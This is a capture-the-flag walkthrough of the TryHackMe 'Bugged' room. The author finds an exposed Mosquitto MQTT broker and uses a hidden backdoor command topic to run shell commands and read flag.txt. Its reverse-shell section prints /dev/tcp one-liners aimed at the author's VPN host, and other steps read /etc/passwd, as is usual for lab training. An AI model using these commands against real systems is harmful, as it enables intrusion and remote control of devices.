# TryHackMe – Bugged: Complete Walkthrough

## 1. Introduction

The room *Bugged* focuses on investigating unusual network communication between smart-home devices. The objective is to identify the communication protocol, enumerate its messages, discover a hidden configuration, and use the exposed command functionality to retrieve the flag.

Instead of exploiting a traditional web application or obtaining a conventional SSH session, the solution uses MQTT (Message Queuing Telemetry Transport).

**Target IP:** `10.49.189.122`

---

## 2. Initial Port Scanning

I started with a basic Nmap scan to identify running services and their versions:

```bash
sudo nmap -sCV 10.49.189.122
```

The initial scan did not reveal useful open ports among the 1,000 most common TCP ports.

I then decided to scan all TCP ports. Since this involves checking 65,535 ports, I used `-T4` for faster scanning:

```bash
sudo nmap -sCV -T4 -p- 10.49.189.122
```

The important services identified on my target were:

| Port | Service | Version |
|---|---|---|
| 22/tcp | SSH | OpenSSH 8.2p1 Ubuntu |
| 1883/tcp | MQTT | Mosquitto 2.0.14 |

Port `1883` was particularly interesting because it is the default port for MQTT communication.

### What is MQTT?

MQTT stands for Message Queuing Telemetry Transport. It is a lightweight messaging protocol commonly used in IoT environments.

It allows devices to communicate through a central component called an MQTT broker.

Two important MQTT operations are:

- **Publish:** Send a message to a topic.
- **Subscribe:** Listen for messages published to a topic.

In this room, the MQTT broker was running Mosquitto.

If Mosquitto clients are not installed, they can be installed using:

```bash
sudo apt update
sudo apt install mosquitto mosquitto-clients
```

---

## 3. Enumerating MQTT Topics

After identifying MQTT, I wanted to discover which topics were available and what information they contained.

I used `mosquitto_sub` with the wildcard `#`:

```bash
mosquitto_sub -h 10.49.189.122 -p 1883 -t "#" -v
```

Command breakdown:

- `mosquitto_sub`: MQTT subscription client.
- `-h`: Specifies the target host.
- `-p`: Specifies the MQTT port.
- `-t "#"`: Subscribes to all accessible topics.
- `-v`: Displays both topic names and their messages.

The output contained messages from different smart-home devices, including:

```text
frontdeck/camera
storage/thermostat
livingroom/speaker
patio/lights
kitchen/toaster
```

Their messages contained device-related information, such as:

- Camera coordinates and movement status.
- Thermostat temperature.
- Speaker volume.
- Light color and status.
- Toaster temperature and operating status.

Most of these messages were ordinary device-status updates.

However, while monitoring the messages, I discovered something more interesting:

```text
yR3gPp0r8Y/AGlaMxmHJe/qV66JF5qmH/config
```

This topic contained a Base64-encoded payload rather than ordinary device-status information.

I stopped the continuous subscription using:

```text
Ctrl + C
```

---

## 4. Decoding the Hidden Configuration

The discovered payload looked like Base64, so I decoded it directly in the terminal.

```bash
echo "eyJpZCI6ImNkZDFiMWMwLTFjNDAtNGIwZi04ZTIyLTYxYjM1NzU0OGI3ZCIsInJlZ2lzdGVyZWRfY29tbWFuZHMiOlsiSEVMUCIsIkNNRCIsIlNZUyJdLCJwdWJfdG9waWMiOiJVNHZ5cU5sUXRmLzB2b3ptYVp5TFQvMTVIOVRGNkNIZy9wdWIiLCJzdWJfdG9waWMiOiJYRDJyZlI5QmV6L0dxTXBSU0VvYmgvVHZMUWVoTWcwRS9zdWIifQ==" | base64 -d
```

Decoded output:

```json
{
  "id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d",
  "registered_commands": [
    "HELP",
    "CMD",
    "SYS"
  ],
  "pub_topic": "U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub",
  "sub_topic": "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub"
}
```

This configuration revealed three important things:

1. The device had a unique ID.
2. Three commands were registered: `HELP`, `CMD`, and `SYS`.
3. Two additional MQTT topics were used for communication.

The most important discovery was the relationship between `pub_topic` and `sub_topic`.

### Understanding the topic direction

This part is easy to misunderstand.

| Topic | Purpose | What we should do |
|---|---|---|
| `/pub` | Device publishes its responses here | Subscribe to it |
| `/sub` | Device receives commands here | Publish to it |

In other words:

- We subscribe to `/pub` to receive the device's responses.
- We publish to `/sub` to send commands to the device.

This distinction is essential for the rest of the exploitation process.

---

## 5. Listening for Device Responses

First, I started a subscription to the response topic:

```bash
mosquitto_sub -h 10.49.189.122 -p 1883 \
-t "U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub"
```

The terminal remained open because the client was continuously listening for messages.

I kept this terminal running and opened another terminal for publishing messages.

This setup allowed me to send commands separately while receiving their responses.

---

## 6. Testing the MQTT Message Format

Before knowing the correct message format, the next step was to send a simple test message.

```bash
mosquitto_pub -h 10.49.189.122 -p 1883 \
-t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" \
-m "test"
```

The publish operation completed, but it did not directly display a response in the publishing terminal.

Looking at the subscriber terminal, however, revealed a Base64-encoded response:

```text
SW52YWxpZCBtZXNzYWdlIGZvcm1hdC4KRm9ybWF0OiBiYXNlNjQoeyJpZCI6ICI8YmFja2Rvb3IgaWQ+IiwgImNtZCI6ICI8Y29tbWFuZD4iLCAiYXJnIjogIjxhcmd1bWVudD4ifSk=
```

I decoded it:

```bash
echo "SW52YWxpZCBtZXNzYWdlIGZvcm1hdC4KRm9ybWF0OiBiYXNlNjQoeyJpZCI6ICI8YmFja2Rvb3IgaWQ+IiwgImNtZCI6ICI8Y29tbWFuZD4iLCAiYXJnIjogIjxhcmd1bWVudD4ifSk=" | base64 -d
```

The response was:

```text
Invalid message format.
Format: base64({"id": "", "cmd": "", "arg": ""})
```

This error revealed the expected message structure.

The device expected a Base64-encoded JSON object containing three fields:

- `id`: Request identifier.
- `cmd`: Command to execute.
- `arg`: Argument or command input.

The configuration had already revealed the supported command names:

```text
HELP
CMD
SYS
```

The `CMD` option was particularly interesting because it was used to execute shell commands.

---

## 7. Executing Commands Through MQTT

Now that I understood the required format, I prepared a properly structured JSON message.

The general format was:

```json
{
  "id": "request-id",
  "cmd": "CMD",
  "arg": "command-to-execute"
}
```

The complete JSON message had to be Base64-encoded before publishing it.

### Step 1: Test with `whoami`

I started with a basic command:

```bash
echo '{"id":"cdd1b1c0-1c40-4b0f-8e22-61b357548b7d","cmd":"CMD","arg":"whoami"}' | base64
```

This generated the encoded message.

I published that output to the `/sub` topic:

```bash
mosquitto_pub -h 10.49.189.122 -p 1883 \
-t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" \
-m "BASE64_ENCODED_MESSAGE"
```

The subscriber terminal received a response.

After decoding the response, the result was:

```json
{
  "id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d",
  "response": "challenge\n"
}
```

This indicated that the command was running under the `challenge` user.

### Step 2: List the Files Using `ls`

Next, I wanted to inspect the current directory.

I created another JSON message:

```bash
echo '{"id":"cdd1b1c0-1c40-4b0f-8e22-61b357548b7d","cmd":"CMD","arg":"ls"}' | base64
```

I published its Base64 output to the same command topic:

```bash
mosquitto_pub -h 10.49.189.122 -p 1883 \
-t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" \
-m "BASE64_ENCODED_MESSAGE"
```

The decoded response was:

```json
{
  "id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d",
  "response": "flag.txt\n"
}
```

The output confirmed that a file named `flag.txt` was present in the current working directory.

### Step 3: Retrieve the Flag Using `cat`

Since `flag.txt` was available, I used the `cat` command to read it.

First, I encoded the JSON request:

```bash
echo '{"id":"cdd1b1c0-1c40-4b0f-8e22-61b357548b7d","cmd":"CMD","arg":"cat flag.txt"}' | base64
```

Then I published the resulting Base64 message:

```bash
mosquitto_pub -h 10.49.189.122 -p 1883 \
-t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" \
-m "BASE64_ENCODED_MESSAGE"
```

The subscriber received the response containing the flag.

**Flag:** `[Insert your actual flag here]`

This completed the main objective of the room.

---

## 8. Additional Command Enumeration: HELP

After retrieving the flag, I explored the other registered commands to understand the device's functionality.

The configuration had revealed a `HELP` command.

I generated a request:

```bash
echo '{"id":"cdd1b1c0-1c40-4b0f-8e22-61b357548b7d","cmd":"HELP","arg":""}' | base64
```

Then published it:

```bash
mosquitto_pub -h 10.49.189.122 -p 1883 \
-t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" \
-m "BASE64_ENCODED_MESSAGE"
```

The decoded response explained the available message format and commands:

```text
Message format:

Base64({
    "id": "",
    "cmd": "",
    "arg": ""
})

Commands:

HELP: Display help message (takes no arg)
CMD: Run a shell command
SYS: Return system information (takes no arg)
```

This confirmed that `CMD` was the command-execution functionality, while `HELP` simply displayed instructions.

---

## 9. Additional Command Enumeration: SYS

The next registered command was `SYS`.

It could be used to retrieve system information.

I generated the request:

```bash
echo '{"id":"cdd1b1c0-1c40-4b0f-8e22-61b357548b7d","cmd":"SYS","arg":""}' | base64
```

I published the encoded message to the `/sub` topic:

```bash
mosquitto_pub -h 10.49.189.122 -p 1883 \
-t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" \
-m "BASE64_ENCODED_MESSAGE"
```

The decoded response was:

```json
{
  "id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d",
  "response": "Linux x64 5.4.0-105-generic"
}
```

This revealed that the underlying system was running Linux x64 with kernel version `5.4.0-105-generic`.

---

## 10. Identifying the Challenge User

The `whoami` command had returned:

```text
challenge
```

I wanted to verify whether `challenge` was actually a system user.

For this, I used the `CMD` functionality again and requested:

```bash
cat /etc/passwd
```

I encoded the request:

```bash
echo '{"id":"cdd1b1c0-1c40-4b0f-8e22-61b357548b7d","cmd":"CMD","arg":"cat /etc/passwd"}' | base64
```

Then published the resulting message:

```bash
mosquitto_pub -h 10.49.189.122 -p 1883 \
-t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" \
-m "BASE64_ENCODED_MESSAGE"
```

The response contained the system's user entries.

The final entry was:

```text
challenge:x:1000:1000::/home/challenge:/bin/sh
```

This confirmed that:

- Username: `challenge`
- UID: `1000`
- GID: `1000`
- Home directory: `/home/challenge`
- Login shell: `/bin/sh`

---

## 11. My Reverse Shell Attempts

After discovering that the `CMD` command could execute shell commands, I also attempted to obtain an interactive reverse shell on my Kali machine.

My Kali VPN interface was:

```text
tun0: 192.168.135.222
```

I initially attempted the following shell command:

```bash
sh -i >& /dev/tcp/192.168.135.222/9001 0>&1
```

However, the target returned:

```text
/bin/sh: 1: Syntax error: Bad fd number
```

### Why did this happen?

The command used Bash-style redirection:

```bash
>&
```

But the command was being executed through `/bin/sh`, which did not accept that syntax.

I checked whether Bash was available:

```bash
which bash
```

Output:

```text
/bin/bash
```

Bash was installed, so I tried executing the command through Bash instead:

```bash
bash -c 'bash -i >& /dev/tcp/192.168.135.222/9001 0>&1'
```

This time, the syntax issue was resolved, but the connection failed:

```text
bash: connect: Network is unreachable
bash: line 1: /dev/tcp/192.168.135.222/9001: Network is unreachable
```

This indicated that the target could not establish the requested connection to my Kali VPN address.

### Investigating the Network

I tried checking the target's network configuration:

```bash
ip route
ip addr
```

But the target returned:

```text
/bin/sh: 1: ip: not found
```

Since the `ip` utility was unavailable, I used the `/proc` filesystem instead.

```bash
cat /proc/net/route
```

The relevant output was:

```text
Iface  Destination  Gateway  Flags  RefCnt  Use  Metric  Mask
eth0   000012AC     00000000  0001   0      0    0       0000FFFF
```

I also checked the target's IP address:

```bash
hostname -I
```

Output:

```text
172.18.0.2
```

This showed that the target was using the internal address `172.18.0.2` on `eth0`.

On Kali, I checked the available network interfaces:

```bash
ip -br addr
```

The relevant interfaces included:

```text
wlan0       UP       192.168.18.36/24
docker0     DOWN     172.17.0.1/16
tun0        UNKNOWN  192.168.135.222/18
```

My VPN address was `192.168.135.222` on `tun0`.

I then checked how Kali would route traffic to the target's internal address:

```bash
ip route get 172.18.0.2
```

Output:

```text
172.18.0.2 via 192.168.18.1 dev wlan0 src 192.168.18.36 uid 1000
```

This showed that Kali selected `wlan0` rather than `tun0` for that particular destination.

However, this check alone does not establish the exact return route from the target to Kali's VPN address.

### Was a Reverse Shell Necessary?

No. A reverse shell was not necessary to complete this room.

The important discovery was that the MQTT `CMD` functionality already allowed remote shell command execution.

I could execute commands such as:

```bash
whoami
ls
cat flag.txt
cat /etc/passwd
```

The output was returned through the MQTT response topic.

Therefore, I did not need a separate interactive shell to enumerate files or retrieve the flag.

My reverse-shell attempts failed with a network-reachability error, and I did not obtain an interactive shell. This does not prove that a reverse shell could never work under different network conditions. It only establishes that my attempted connection did not work in this setup.

The MQTT command-execution mechanism was sufficient for the challenge.

---

## 12. Final Findings

| Finding | Result |
|---|---|
| Target service | Mosquitto MQTT |
| MQTT port | 1883 |
| Hidden configuration | Discovered through wildcard subscription |
| Encoding | Base64 |
| Available commands | HELP, CMD, SYS |
| Command execution | Available through CMD |
| System user | challenge |
| Operating system | Linux x64 |
| Flag file | flag.txt |
| Reverse shell | Attempted, unsuccessful |
| Flag retrieval | Successful through MQTT |

## 13. Conclusion

The main lesson from this room was that MQTT is not just a protocol for exchanging ordinary IoT device-status messages. If an MQTT broker exposes sensitive topics and a connected device accepts commands without appropriate authorization, the communication channel can become an entry point for command execution.

The most important steps were:

1. Enumerating all TCP ports to discover MQTT.
2. Subscribing to the wildcard topic to discover device messages.
3. Identifying and decoding the hidden configuration.
4. Understanding the difference between the device's publish and subscribe topics.
5. Discovering the required Base64-encoded JSON message format.
6. Using the `CMD` command to execute shell commands.
7. Listing and reading `flag.txt` through MQTT.

The reverse-shell attempt was an additional experiment, not a requirement for solving the room. The intended command interface was already sufficient to retrieve the flag.

**Room completed using MQTT-based command execution.**
